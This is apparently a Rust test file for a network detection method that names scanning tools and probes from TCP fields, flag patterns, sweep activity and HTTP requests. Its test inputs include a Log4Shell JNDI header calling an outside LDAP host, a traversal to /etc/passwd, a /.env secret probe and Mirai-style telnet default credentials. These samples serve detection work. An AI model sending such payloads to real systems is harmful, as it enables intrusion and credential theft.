use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;
use std::time::{Duration, SystemTime};

use pf_core::{
    Confidence, Context, Endpoint, MethodManifest, Observation, Outcome, Session, SourceActivity, TcpFeatures,
    TcpHeader, TcpOptionKind, TcpQuirk, Transport,
};

use super::*;
use Confidence::*;

const CLIENT: Endpoint = Endpoint {
    addr: IpAddr::V4(Ipv4Addr::new(198, 51, 100, 7)),
    port: 61000,
};
const SERVER_ADDR: Ipv4Addr = Ipv4Addr::new(203, 0, 113, 10);
const PSH: u8 = 0x08;

fn shipped() -> Box<dyn Method> {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("manifests");
    let manifest = MethodManifest::from_yaml(&std::fs::read_to_string(dir.join("scanner.yaml")).unwrap()).unwrap();
    build(manifest, &dir).unwrap()
}

/// A client segment to `port`, with the TCP fields `f` sets on a Linux-like
/// SYN (TTL 64, full option set, a random-looking IP ID).
fn segment(port: u16, flags: u8, payload: &[u8], f: impl FnOnce(&mut TcpFeatures)) -> Observation {
    let mut tcp = TcpFeatures {
        ttl: 64,
        ip_option_len: 0,
        quirks: Default::default(),
        window: 64240,
        mss: Some(1460),
        window_scale: Some(7),
        sack_permitted: true,
        timestamp: true,
        option_order: vec![
            TcpOptionKind::Mss,
            TcpOptionKind::SackPermitted,
            TcpOptionKind::Timestamp,
            TcpOptionKind::Nop,
            TcpOptionKind::WindowScale,
        ],
        eol_padding: None,
        options_truncated: false,
        header: TcpHeader {
            flags,
            seq: 0x1234_5678,
            ip_id: Some(0x0bad),
            timestamps: Some((1_000_000, 0)),
            ..Default::default()
        },
    };
    f(&mut tcp);
    Observation {
        at: SystemTime::UNIX_EPOCH,
        source: CLIENT,
        destination: Endpoint {
            addr: IpAddr::V4(SERVER_ADDR),
            port,
        },
        transport: Transport::Tcp,
        payload: payload.to_vec(),
        stage_hint: None,
        tcp: Some(tcp),
    }
}

/// A raw-socket tool's SYN: TTL 255 sent, no options.
fn bare(tcp: &mut TcpFeatures) {
    tcp.ttl = 243;
    tcp.window = 65535;
    tcp.option_order.clear();
    tcp.mss = None;
    tcp.window_scale = None;
    tcp.sack_permitted = false;
    tcp.timestamp = false;
    tcp.header.timestamps = None;
}

fn session_of(segments: Vec<Observation>) -> Session {
    let mut segments = segments.into_iter();
    let mut session = Session::open(segments.next().unwrap());
    for s in segments {
        session.push(s);
    }
    session
}

/// A handshake to `port`, then the client sends `payload`.
fn request(port: u16, payload: &[u8]) -> Session {
    session_of(vec![
        segment(port, TcpHeader::SYN, b"", |_| {}),
        segment(port, TcpHeader::ACK, b"", |_| {}),
        segment(port, TcpHeader::ACK | PSH, payload, |_| {}),
    ])
}

fn run_on(session: &Session, is_final: bool) -> (Outcome, HashMap<String, (String, Confidence)>) {
    let outcome = shipped().extract(&Context::new(session, &[], is_final, false)).unwrap();
    let said = outcome
        .evidence()
        .iter()
        .map(|e| (e.key.clone(), (e.value.clone(), e.confidence)))
        .collect();
    (outcome, said)
}

fn run(session: &Session) -> HashMap<String, (String, Confidence)> {
    run_on(session, true).1
}

fn value<'a>(said: &'a HashMap<String, (String, Confidence)>, key: &str) -> Option<&'a str> {
    said.get(key).map(|(v, _)| v.as_str())
}

// ----------------------------------------------------------------- craft

#[test]
fn zmap_is_named_by_its_ip_id() {
    let said = run(&session_of(vec![segment(23, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.header.ip_id = Some(54321);
    })]));
    assert_eq!(said["client"], ("zmap".into(), Strong));
    assert_eq!(value(&said, "crafted"), Some("initial ttl 255, no tcp options, ip-id 54321 (zmap)"));
}

/// masscan with an MSS option: ja4db's row for this SYN says Nmap. The IP
/// ID says masscan.
#[test]
fn masscan_is_named_by_its_ip_id_formula() {
    let port = 8080;
    let seq = 0xdead_beef_u32;
    let ip_id = ((u32::from(SERVER_ADDR) ^ u32::from(port) ^ seq) & 0xffff) as u16;
    let said = run(&session_of(vec![segment(port, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.window = 1024;
        t.option_order = vec![TcpOptionKind::Mss];
        t.mss = Some(1460);
        t.header.seq = seq;
        t.header.ip_id = Some(ip_id);
    })]));
    assert_eq!(said["client"], ("masscan".into(), Strong));
    assert!(value(&said, "crafted").unwrap().contains("(masscan)"), "{said:?}");
}

#[test]
fn mirai_is_named_by_its_sequence_number() {
    let said = run(&session_of(vec![segment(23, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.ttl = 52;
        t.window = 33398;
        t.header.seq = u32::from(SERVER_ADDR);
    })]));
    assert_eq!(said["client"], ("mirai scanner".into(), Strong));
}

#[test]
fn nmap_os_detection_is_named_by_its_timestamp() {
    let said = run(&session_of(vec![segment(22, TcpHeader::SYN, b"", |t| {
        t.window = 1;
        t.header.timestamps = Some((u32::MAX, 0));
    })]));
    assert_eq!(said["client"], ("nmap".into(), Strong));
    assert_eq!(said["activity"], ("os detection (nmap)".into(), Strong));
}

/// A SYN with no options names no tool, but no OS sends one.
#[test]
fn a_bare_syn_is_a_scanner_s() {
    let said = run(&session_of(vec![segment(23, TcpHeader::SYN, b"", bare)]));
    assert_eq!(said["client"], ("scanner".into(), Likely));
}

/// Windows' option layout (MSS, NOP, WS, NOP, NOP, SOK) with window 65535
/// and scale 8: Windows Server 2025's SYN, and ZMap 4.1's default probe.
/// No DF, as `segment` sets none.
fn windows_layout(t: &mut TcpFeatures) {
    t.window = 65535;
    t.window_scale = Some(8);
    t.timestamp = false;
    t.header.timestamps = None;
    t.option_order = vec![
        TcpOptionKind::Mss,
        TcpOptionKind::Nop,
        TcpOptionKind::WindowScale,
        TcpOptionKind::Nop,
        TcpOptionKind::Nop,
        TcpOptionKind::SackPermitted,
    ];
}

/// Windows sends at 128; received at 52 it left at 64. With DF set it is
/// not ZMap's probe, so it names no tool.
#[test]
fn an_os_layout_at_a_ttl_that_os_never_sends_is_a_scanner_s() {
    let said = run(&session_of(vec![segment(445, TcpHeader::SYN, b"", |t| {
        windows_layout(t);
        t.ttl = 52;
        t.quirks.insert(TcpQuirk::Df);
    })]));
    assert_eq!(said["client"], ("scanner".into(), Likely));
    assert_eq!(value(&said, "crafted"), Some("windows option layout at initial ttl 64"));
}

/// ZMap 4.1's default probe: Windows' options, window 65535, no DF, sent
/// at 64. The SYN alone is Likely; the client's RST to the SYN-ACK, which
/// its kernel sends, makes it Strong.
#[test]
fn zmap_s_windows_style_probe_is_named() {
    let probe = |t: &mut TcpFeatures| {
        windows_layout(t);
        t.ttl = 50;
        t.header.ip_id = Some(0x3c1a);
    };
    let alone = run(&session_of(vec![segment(8443, TcpHeader::SYN, b"", probe)]));
    assert_eq!(alone["client"], ("zmap".into(), Likely));
    assert_eq!(
        value(&alone, "crafted"),
        Some("windows option layout at initial ttl 64, window 65535, no df (zmap 4.1+ windows-style probe)")
    );
    let reset = run(&session_of(vec![
        segment(8443, TcpHeader::SYN, b"", probe),
        segment(8443, TcpHeader::RST, b"", |t| t.ttl = 50),
    ]));
    assert_eq!(reset["client"], ("zmap".into(), Strong));
}

/// `--probe-ttl 255`: no OS sends Windows' options at 255.
#[test]
fn zmap_s_windows_style_probe_at_255_is_named() {
    let said = run(&session_of(vec![segment(23, TcpHeader::SYN, b"", |t| {
        windows_layout(t);
        t.ttl = 241;
    })]));
    assert_eq!(said["client"], ("zmap".into(), Likely));
}

/// Windows Server 2025 sends the same options, window and scale, with DF and
/// at 128. Without DF at 128 a middlebox may have cleared it: no claim
/// either.
#[test]
fn windows_server_2025_is_not_zmap() {
    for df in [true, false] {
        let said = run(&session_of(vec![segment(443, TcpHeader::SYN, b"", |t| {
            windows_layout(t);
            t.ttl = 117;
            if df {
                t.quirks.insert(TcpQuirk::Df);
            }
        })]));
        assert!(said.is_empty(), "df {df}: {said:?}");
    }
}

/// A client that completes the handshake is not ZMap, which never does.
#[test]
fn a_zmap_shaped_syn_that_completes_the_handshake_is_not_zmap() {
    let said = run(&session_of(vec![
        segment(443, TcpHeader::SYN, b"", |t| {
            windows_layout(t);
            t.ttl = 50;
        }),
        segment(443, TcpHeader::ACK, b"", |t| t.ttl = 50),
    ]));
    assert!(!said.contains_key("client"), "{said:?}");
    assert_eq!(value(&said, "crafted"), Some("windows option layout at initial ttl 64"));
}

/// ZMap's probes are IPv4; over IPv6 there is no DF to miss, and Windows
/// arrives at a hop limit of 64.
#[test]
fn a_zmap_shaped_syn_over_ipv6_is_not_zmap() {
    let v6 = |a: u16| IpAddr::V6(std::net::Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, a));
    let mut syn = segment(443, TcpHeader::SYN, b"", |t| {
        windows_layout(t);
        t.ttl = 64;
    });
    syn.source.addr = v6(1);
    syn.destination.addr = v6(2);
    assert!(run(&session_of(vec![syn])).is_empty());
}

/// A SYN captured at `secs` past the Unix epoch.
fn at(mut syn: Observation, secs: u64) -> Observation {
    syn.at = SystemTime::UNIX_EPOCH + Duration::from_secs(secs);
    syn
}

const CAPTURED: u64 = 1_790_000_000;

/// `--probe-args=linux`: Linux's own layout and TTL, but window 65535, no
/// DF, and the probe's Unix time as its timestamp.
#[test]
fn zmap_s_linux_style_probe_is_named_by_its_clock() {
    let probe = |own: u32| {
        at(
            segment(80, TcpHeader::SYN, b"", move |t| {
                t.window = 65535;
                t.ttl = 49;
                t.header.timestamps = Some((own, 0));
            }),
            CAPTURED,
        )
    };
    let said = run(&session_of(vec![probe(CAPTURED as u32 - 3)]));
    assert_eq!(said["client"], ("zmap".into(), Strong));
    assert_eq!(value(&said, "crafted"), Some("timestamp = unix time (zmap 4.1+ linux-style probe)"));
    // The same SYN with an ordinary timestamp: a Linux host behind a box
    // that cleared DF.
    assert!(run(&session_of(vec![probe(3_209_603_805)])).is_empty());
}

/// `--probe-args=bsd`: macOS' layout, padded with two EOLs.
#[test]
fn zmap_s_bsd_style_probe_is_named_by_its_clock() {
    let said = run(&session_of(vec![at(
        segment(443, TcpHeader::SYN, b"", |t| {
            t.window = 65535;
            t.window_scale = Some(6);
            t.ttl = 55;
            t.option_order = vec![
                TcpOptionKind::Mss,
                TcpOptionKind::Nop,
                TcpOptionKind::WindowScale,
                TcpOptionKind::Nop,
                TcpOptionKind::Nop,
                TcpOptionKind::Timestamp,
                TcpOptionKind::SackPermitted,
                TcpOptionKind::Eol,
            ];
            t.eol_padding = Some(1);
            t.header.timestamps = Some((CAPTURED as u32 + 40, 0));
        }),
        CAPTURED,
    )]));
    assert_eq!(said["client"], ("zmap".into(), Strong));
}

/// The MSS a clamping network lowers (Azure, to 1440) does not hide ZMap's
/// probe; a higher one is not ZMap's.
#[test]
fn zmap_is_named_through_an_mss_clamp() {
    let probe = |mss| {
        run(&session_of(vec![segment(6066, TcpHeader::SYN, b"", |t| {
            windows_layout(t);
            t.ttl = 51;
            t.mss = Some(mss);
        })]))
    };
    assert_eq!(probe(1440)["client"], ("zmap".into(), Likely));
    assert_eq!(probe(8960)["client"], ("scanner".into(), Likely));
}

/// ZMap's Linux-style probe with the send time packed in its timestamp: a
/// SYN of MAWI 2026, sent 0.08 s before it was captured.
#[test]
fn a_modified_zmap_is_named_by_the_send_time_it_packs() {
    let probe = |own: u32| {
        let syn = segment(8807, TcpHeader::SYN, b"", move |t| {
            t.window = 65535;
            t.ttl = 55;
            t.header.timestamps = Some((own, 0));
        });
        run(&session_of(vec![at(syn, 1_789_966_800)]))
    };
    let said = probe(0xd007_de3b);
    assert_eq!(said["client"], ("zmap".into(), Likely));
    assert!(value(&said, "crafted").unwrap().contains("modified zmap"), "{said:?}");
    // Another second, and a low part that is no microsecond count.
    assert!(probe(0x4007_de3b).is_empty());
    assert!(probe(0xd0ff_ffff).is_empty());
}

/// The low byte of the clock wraps every 256 seconds.
#[test]
fn a_packed_send_time_may_straddle_the_wrap() {
    let syn = segment(8807, TcpHeader::SYN, b"", |t| {
        t.window = 65535;
        t.header.timestamps = Some((0xff0f_0000, 0));
    });
    let said = run(&session_of(vec![at(syn, 0x6ab0_b800)]));
    assert_eq!(said["client"], ("zmap".into(), Likely));
}

/// masscan with `--tcp-wscale` and `--tcp-tsecho`: named by its formula on
/// options no OS sends, but not on an OS's own.
#[test]
fn masscan_with_options_is_named_by_its_ip_id_formula() {
    let probe = |order: Vec<TcpOptionKind>| {
        run(&session_of(vec![segment(3389, TcpHeader::SYN, b"", |t| {
            t.ttl = 119;
            t.window_scale = Some(8);
            t.option_order = order;
            t.quirks.insert(TcpQuirk::Df);
            t.header.ip_id = Some(((u32::from(SERVER_ADDR) ^ 3389 ^ t.header.seq) & 0xffff) as u16);
        })]))
    };
    use TcpOptionKind::{Mss, Nop, SackPermitted, Timestamp, WindowScale};
    let said = probe(vec![Mss, Nop, WindowScale, Timestamp, Nop, Nop]);
    assert_eq!(said["client"], ("masscan".into(), Likely));
    let windows = probe(vec![Mss, Nop, WindowScale, Nop, Nop, SackPermitted]);
    assert!(windows.is_empty(), "{windows:?}");
}

/// SinFP3's probe, from its source: window 5840, timestamp `DEAD`.
fn sinfp3(t: &mut TcpFeatures) {
    t.window = 5840;
    t.window_scale = Some(1);
    t.ttl = 54;
    t.quirks.insert(TcpQuirk::Df);
    t.option_order = vec![
        TcpOptionKind::Mss,
        TcpOptionKind::Timestamp,
        TcpOptionKind::WindowScale,
        TcpOptionKind::SackPermitted,
        TcpOptionKind::Eol,
    ];
    t.header.timestamps = Some((0x4445_4144, 0));
}

/// Upstream's sequence number is random; ONYPHE's is the ports' product
/// less one, here past 32 bits' sign (61000 * 50075 - 1).
#[test]
fn sinfp3_is_named_by_its_timestamp() {
    let upstream = run(&session_of(vec![segment(22, TcpHeader::SYN, b"", sinfp3)]));
    assert_eq!(upstream["client"], ("sinfp".into(), Strong));
    assert_eq!(value(&upstream, "crafted"), Some("timestamp \"DEAD\" (sinfp3)"));
    let onyphe = run(&session_of(vec![segment(50075, TcpHeader::SYN, b"", |t| {
        sinfp3(t);
        t.header.seq = 61000 * 50075 - 1;
    })]));
    assert_eq!(onyphe["client"], ("sinfp".into(), Strong));
    assert_eq!(
        value(&onyphe, "crafted"),
        Some("timestamp \"DEAD\" (sinfp3), seq = sport * dport - 1 (onyphe)")
    );
}

/// Censys: Linux's layout and TTL, its own window and scale, no DF, and a
/// Unix time months old for a timestamp.
#[test]
fn censys_is_named_by_its_stale_clock() {
    let probe = |own: u32, df: bool, then: &[u8]| {
        let mut sent = vec![segment(1963, TcpHeader::SYN, b"", |t| {
            t.window = 42340;
            t.window_scale = Some(10);
            t.ttl = 55;
            t.header.timestamps = Some((own, 0));
            if df {
                t.quirks.insert(TcpQuirk::Df);
            }
        })];
        sent.extend(then.iter().map(|flags| segment(1963, *flags, b"", |t| t.ttl = 55)));
        run(&session_of(sent.into_iter().map(|o| at(o, 1_789_966_800)).collect()))
    };
    let said = probe(1_774_149_712, false, &[]);
    assert_eq!(said["client"], ("censys".into(), Strong));
    // A Linux host with a large receive buffer: DF, or a clock of its own,
    // or a handshake it completes.
    assert!(probe(1_774_149_712, true, &[]).is_empty());
    assert!(probe(3_209_603_805, false, &[]).is_empty());
    assert!(probe(1_774_149_712, false, &[TcpHeader::ACK]).is_empty());
}

/// MSS alone from `port`, received at `ttl`, no DF.
fn mss_alone(port: u16, ttl: u8, window: u16) -> Observation {
    let mut syn = segment(8443, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.ttl = ttl;
        t.window = window;
        t.mss = Some(1460);
        t.option_order = vec![TcpOptionKind::Mss];
    });
    syn.source.port = port;
    syn
}

#[test]
fn driftnet_is_named_by_its_window_and_ports() {
    let said = run(&session_of(vec![mss_alone(44895, 239, 14600)]));
    assert_eq!(said["client"], ("driftnet".into(), Likely));
    for other in [mss_alone(1200, 239, 14600), mss_alone(44895, 239, 14601), mss_alone(44895, 50, 14600)] {
        let said = run(&session_of(vec![other]));
        assert!(!said.contains_key("client"), "{said:?}");
    }
}

/// Shodan: a listed source port at TTL 128 without DF, on either option set.
/// A RST shows a stateless scanner, not whose: still Likely.
#[test]
fn shodan_is_named_by_its_source_port() {
    let said = run(&session_of(vec![mss_alone(29011, 118, 56879)]));
    assert_eq!(said["client"], ("shodan".into(), Likely));

    let linux_style = |port: u16, df: bool| {
        let mut syn = segment(443, TcpHeader::SYN, b"", |t| {
            t.window = 53828;
            t.ttl = 114;
            if df {
                t.quirks.insert(TcpQuirk::Df);
            }
        });
        syn.source.port = port;
        let mut reset = segment(443, TcpHeader::RST, b"", |t| t.ttl = 114);
        reset.source.port = port;
        run(&session_of(vec![syn, reset]))
    };
    assert_eq!(linux_style(20012, false)["client"], ("shodan".into(), Likely));
    // Another port, or DF: only Linux's layout at a TTL it never sends.
    assert_eq!(linux_style(20013, false)["client"], ("scanner".into(), Likely));
    assert_eq!(linux_style(20012, true)["client"], ("scanner".into(), Likely));
    // An IoT device sends the same MSS-only SYN from an ephemeral port.
    assert!(run(&session_of(vec![mss_alone(50123, 118, 5840)])).is_empty());
}

#[test]
fn a_malformed_shodan_port_list_is_refused() {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("manifests");
    let mut manifest =
        MethodManifest::from_yaml(&std::fs::read_to_string(dir.join("scanner.yaml")).unwrap()).unwrap();
    manifest.params.insert("shodan-ports".into(), serde_yaml::from_str("[20012, 70000]").unwrap());
    assert!(build(manifest.clone(), &dir).is_err());
    manifest.params.remove("shodan-ports");
    assert!(build(manifest, &dir).is_ok());
}

/// The tools no one has named: crafted, and no more is said.
#[test]
fn unnamed_tools_are_told_by_their_arithmetic() {
    // IP ID = source port (61000) - 1024.
    let port_id = |ip_id: u16| {
        run(&session_of(vec![segment(9443, TcpHeader::SYN, b"", |t| {
            windows_layout(t);
            t.window = 61690;
            t.ttl = 116;
            t.quirks.insert(TcpQuirk::Df);
            t.header.ip_id = Some(ip_id);
        })]))
    };
    assert_eq!(port_id(59976)["client"], ("scanner".into(), Strong));
    assert!(port_id(59977).is_empty());

    // Sequence number = destination ^ port, IP ID its low half. On an
    // anonymised trace only the second shows.
    let xor = |seq: u32| {
        run(&session_of(vec![segment(1190, TcpHeader::SYN, b"", |t| {
            t.window = 65535;
            t.window_scale = Some(13);
            t.timestamp = false;
            t.header.timestamps = None;
            t.quirks.insert(TcpQuirk::Df);
            t.option_order = vec![
                TcpOptionKind::Mss,
                TcpOptionKind::SackPermitted,
                TcpOptionKind::Nop,
                TcpOptionKind::WindowScale,
                TcpOptionKind::Eol,
            ];
            t.header.seq = seq;
            t.header.ip_id = Some(seq as u16);
        })]))
    };
    let seq = u32::from(SERVER_ADDR) ^ 1190;
    assert_eq!(xor(seq)["client"], ("scanner".into(), Strong));
    assert_eq!(value(&xor(seq), "crafted"), Some("seq = dst ^ port"));
    assert_eq!(xor(0x1234_5678)["client"], ("scanner".into(), Likely));

    // Linux's IP header on a raw TCP socket.
    let raw = |df: bool| {
        let mut syn = mss_alone(51778, 51, 1024);
        let tcp = syn.tcp.as_mut().unwrap();
        tcp.header.ip_id = Some(0);
        if df {
            tcp.quirks.insert(TcpQuirk::Df);
        }
        run(&session_of(vec![syn]))
    };
    assert_eq!(raw(true)["client"], ("scanner".into(), Likely));
    assert!(raw(false).is_empty());
}

#[test]
fn an_os_layout_at_its_own_ttl_says_nothing() {
    let said = run(&session_of(vec![segment(445, TcpHeader::SYN, b"", |t| {
        windows_layout(t);
        t.ttl = 116;
    })]));
    assert!(said.is_empty(), "{said:?}");
}

/// A client that completes the handshake is a real stack whose TTL was
/// changed: flagged, not claimed, so fusion keeps its OS.
#[test]
fn a_mismatched_layout_that_completes_the_handshake_is_only_flagged() {
    let said = run(&session_of(vec![
        segment(445, TcpHeader::SYN, b"", |t| {
            windows_layout(t);
            t.ttl = 52;
        }),
        segment(445, TcpHeader::ACK, b"", |t| t.ttl = 52),
    ]));
    assert!(!said.contains_key("client"), "{said:?}");
    assert_eq!(value(&said, "crafted"), Some("windows option layout at initial ttl 64"));
}

/// Over IPv6 the hop limit is the router's (its advertisement), not the OS's.
#[test]
fn an_ipv6_hop_limit_says_nothing_about_the_layout() {
    let v6 = |a: u16| IpAddr::V6(std::net::Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, a));
    let mut syn = segment(3910, TcpHeader::SYN, b"", |t| {
        windows_layout(t);
        t.ttl = 64;
    });
    syn.source.addr = v6(1);
    syn.destination.addr = v6(2);
    let said = run(&session_of(vec![syn]));
    assert!(said.is_empty(), "{said:?}");
}

/// macOS ends its options with EOL, which the layout leaves out; above 128
/// it left at 255, which Linux and macOS never use.
#[test]
fn a_trailing_eol_does_not_hide_the_layout() {
    let said = run(&session_of(vec![segment(443, TcpHeader::SYN, b"", |t| {
        t.option_order = vec![
            TcpOptionKind::Mss,
            TcpOptionKind::Nop,
            TcpOptionKind::WindowScale,
            TcpOptionKind::Nop,
            TcpOptionKind::Nop,
            TcpOptionKind::Timestamp,
            TcpOptionKind::SackPermitted,
            TcpOptionKind::Eol,
        ];
        t.ttl = 240;
    })]));
    assert_eq!(value(&said, "crafted"), Some("initial ttl 255, macos option layout at initial ttl 255"));
    assert_eq!(said["client"], ("scanner".into(), Likely));
}

/// A layout list that does not parse stops the method from loading rather
/// than leaving the check silently off.
#[test]
fn a_malformed_layout_list_is_refused() {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("manifests");
    let shipped_manifest =
        MethodManifest::from_yaml(&std::fs::read_to_string(dir.join("scanner.yaml")).unwrap()).unwrap();
    for bad in [
        "[{family: windows, ttl: 128, layout: [mss, bogus]}]",
        "[{family: windows, ttl: 100, layout: [mss]}]",
        "[{family: windows, layout: [mss]}]",
    ] {
        let mut manifest = shipped_manifest.clone();
        manifest.params.insert("layout-ttl".into(), serde_yaml::from_str(bad).unwrap());
        assert!(build(manifest, &dir).is_err(), "{bad}");
    }
    let mut off = shipped_manifest;
    off.params.remove("layout-ttl");
    assert!(build(off, &dir).is_ok());
}

/// On an OS's own SYN a 16-bit IP ID match is chance: no claim.
#[test]
fn address_tells_are_not_read_on_an_os_syn() {
    let said = run(&session_of(vec![segment(23, TcpHeader::SYN, b"", |t| {
        t.header.ip_id = Some(54321);
    })]));
    assert!(said.is_empty(), "{said:?}");
}

/// A browser's visit: nothing to say, and done once its request is in.
#[test]
fn an_ordinary_request_says_nothing() {
    let session = request(80, b"GET / HTTP/1.1\r\nHost: example\r\nUser-Agent: curl/8.5.0\r\n\r\n");
    let (outcome, said) = run_on(&session, false);
    assert!(said.is_empty(), "{said:?}");
    assert!(matches!(outcome, Outcome::Complete(_)), "{outcome:?}");
}

// ----------------------------------------------------------------- flags

#[test]
fn stealth_scans_are_named_by_their_flags() {
    for (flags, name) in [
        (0, "null scan"),
        (TcpHeader::FIN, "fin scan"),
        (TcpHeader::FIN | PSH | TcpHeader::URG, "xmas scan"),
        (TcpHeader::SYN | TcpHeader::FIN, "invalid syn (flags 0x03)"),
    ] {
        let said = run(&session_of(vec![segment(80, flags, b"", |_| {})]));
        assert_eq!(said["activity"], (name.into(), Strong), "flags {flags:#04x}");
        assert!(!said.contains_key("client"), "behaviour is not a client: {said:?}");
    }
}

/// A session first caught mid-stream starts at a segment with ACK.
#[test]
fn a_mid_stream_segment_is_not_a_probe() {
    for flags in [TcpHeader::ACK, TcpHeader::ACK | TcpHeader::FIN, TcpHeader::RST] {
        assert!(run(&session_of(vec![segment(80, flags, b"", |_| {})])).is_empty());
    }
}

// ---------------------------------------------------------------- probes

#[test]
fn secret_hunting() {
    let said = run(&request(80, b"GET /.env HTTP/1.1\r\nHost: x\r\n\r\n"));
    assert_eq!(said["activity"], ("secret hunting".into(), Strong));
    assert_eq!(value(&said, "probe"), Some("credentials and keys: GET /.env HTTP/1.1"));
    assert!(!said.contains_key("client"), "a web scanner keeps its OS: {said:?}");
}

#[test]
fn log4shell_in_a_header() {
    let said = run(&request(
        8080,
        b"GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: ${jndi:ldap://203.0.113.9:1389/a}\r\n\r\n",
    ));
    assert_eq!(said["activity"], ("exploit attempt".into(), Strong));
    assert!(value(&said, "probe").unwrap().starts_with("Log4Shell"), "{said:?}");
}

/// Paths are matched decoded: Nmap's 404 probe is sent percent-encoded.
#[test]
fn nmap_s_404_probe_is_matched_decoded() {
    let said = run(&request(80, b"GET /nice%20ports%2C/Tri%6Eity.txt%2ebak HTTP/1.0\r\n\r\n"));
    assert_eq!(said["activity"], ("service detection (nmap)".into(), Strong));
}

#[test]
fn traversal_is_matched_decoded() {
    let said = run(&request(80, b"GET /cgi-bin/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1\r\n\r\n"));
    assert_eq!(said["activity"], ("exploit attempt; injection".into(), Strong));
}

/// The bare probe is Nmap's or a banner grabber's; the same request with a
/// header is anyone's.
#[test]
fn a_bare_http_1_0_request_is_a_banner_grab() {
    let said = run(&request(80, b"GET / HTTP/1.0\r\n\r\n"));
    assert_eq!(said["activity"], ("banner grab".into(), Likely));
    assert!(run(&request(80, b"GET / HTTP/1.0\r\nHost: x\r\n\r\n")).is_empty());
}

#[test]
fn http_on_a_tls_port() {
    let get = b"GET / HTTP/1.1\r\nHost: x\r\n\r\n";
    assert_eq!(run(&request(443, get))["activity"], ("protocol probe".into(), Likely));
    assert!(run(&request(80, get)).is_empty());
}

#[test]
fn a_bot_checking_for_busybox() {
    let said = run(&request(23, b"root\r\nxc3511\r\nenable\r\nsystem\r\nshell\r\nsh\r\n/bin/busybox MIRAI\r\n"));
    assert_eq!(said["activity"], ("bot commands; login brute force".into(), Strong));
}

/// `\r\n\r\n` is Nmap's probe only if nothing follows it.
#[test]
fn an_exact_probe_waits_for_the_end() {
    let session = request(25, b"\r\n\r\n");
    assert!(!run_on(&session, false).1.contains_key("activity"));
    assert_eq!(run_on(&session, true).1["activity"], ("service detection".into(), Weak));
}

/// A request head still arriving is judged once whole.
#[test]
fn a_split_request_is_judged_whole() {
    let mut session = request(80, b"GET /.e");
    let (outcome, said) = run_on(&session, false);
    assert!(said.is_empty() && matches!(outcome, Outcome::NoMatch), "{outcome:?}");
    session.push(segment(80, TcpHeader::ACK | PSH, b"nv HTTP/1.1\r\n\r\n", |_| {}));
    assert_eq!(run(&session)["activity"].0, "secret hunting");
}

// ----------------------------------------------------------------- sweep

fn activity(ports: u32, hosts: u32, tcp_finished: u32, failed: u32) -> SourceActivity {
    SourceActivity {
        first_seen: SystemTime::UNIX_EPOCH,
        last_seen: SystemTime::UNIX_EPOCH + Duration::from_secs(41),
        sessions: ports.max(hosts),
        ports,
        hosts,
        capped: false,
        finished: tcp_finished,
        tcp_finished,
        failed,
        silent: failed,
    }
}

/// A SYN, then the client's RST: a half-open probe, from a source with this
/// activity.
fn probe_with(activity: SourceActivity) -> Session {
    let mut session = session_of(vec![
        segment(445, TcpHeader::SYN, b"", |_| {}),
        segment(445, TcpHeader::RST, b"", |_| {}),
    ]);
    session.source_activity = Some(activity);
    session
}

#[test]
fn a_failing_port_scan_is_likely_and_a_wide_one_strong() {
    let said = run(&probe_with(activity(20, 1, 20, 19)));
    assert_eq!(said["activity"], ("syn port scan".into(), Likely));
    assert_eq!(value(&said, "sweep"), Some("20 ports, 1 host, 20 sessions in 41s; 19 of 20 ended without a handshake"));

    assert_eq!(run(&probe_with(activity(150, 1, 150, 149)))["activity"], ("syn port scan".into(), Strong));
}

/// Live, before its sessions end: breadth alone, and only a breadth no
/// ordinary client reaches.
#[test]
fn breadth_alone_claims_only_when_very_wide() {
    let said = run(&probe_with(activity(20, 1, 0, 0)));
    assert!(said.contains_key("sweep") && !said.contains_key("activity"), "{said:?}");
    assert_eq!(run(&probe_with(activity(150, 1, 0, 0)))["activity"], ("syn port scan".into(), Likely));
}

/// A busy host's breadth, once its sessions are seen to succeed, is not a
/// scan: the breadth-alone claim is only for before outcomes are known.
#[test]
fn breadth_with_succeeding_sessions_is_no_claim() {
    let said = run(&probe_with(activity(175, 17, 193, 0)));
    assert!(said.contains_key("sweep") && !said.contains_key("activity"), "{said:?}");
}

/// A browser reaches many hosts on 443, and completes its handshakes.
#[test]
fn many_hosts_that_answer_are_not_a_sweep() {
    let said = run(&probe_with(activity(2, 300, 300, 3)));
    assert!(said.contains_key("sweep") && !said.contains_key("activity"), "{said:?}");
}

#[test]
fn a_failing_host_sweep() {
    let said = run(&probe_with(activity(1, 40, 40, 38)));
    assert_eq!(said["activity"], ("syn host sweep".into(), Likely));
}

#[test]
fn a_quiet_source_is_not_mentioned() {
    assert!(run(&probe_with(activity(3, 1, 3, 3))).is_empty());
}

// --------------------------------------------------------------- summary

#[test]
fn findings_are_summarised_strongest_first() {
    let summary = summarise(vec![
        Finding::new("injection", Likely),
        Finding::new("exploit attempt", Strong),
        Finding::new("injection", Likely),
    ]);
    assert_eq!(summary, Some(("exploit attempt; injection".into(), Strong)));
    assert_eq!(summarise(Vec::new()), None);
}

#[test]
fn every_shipped_rule_can_fire() {
    let db: ScannerDb = crate::db::load(
        "scanner",
        &pf_core::DatabaseSpec {
            path: "../db/scanner.yaml".into(),
            format: "rules".into(),
        },
        &Path::new(env!("CARGO_MANIFEST_DIR")).join("manifests"),
    )
    .expect("shipped scanner.yaml should load");
    assert!(db.len() > 40, "{} rules", db.len());
    let file: serde_yaml::Value =
        serde_yaml::from_str(&std::fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("db/scanner.yaml")).unwrap())
            .unwrap();
    let matchers = ["http-methods", "path-prefix", "path-contains", "head-contains", "payload-prefix", "payload-contains", "payload-exact"];
    for rule in file["probes"].as_sequence().unwrap() {
        assert!(
            matchers.iter().any(|m| rule.get(*m).is_some()),
            "rule {:?} has no matcher",
            rule["name"]
        );
    }
}

// ------------------------------------------------- with the other methods

/// masscan's SYN with an MSS option, then its RST, through every shipped
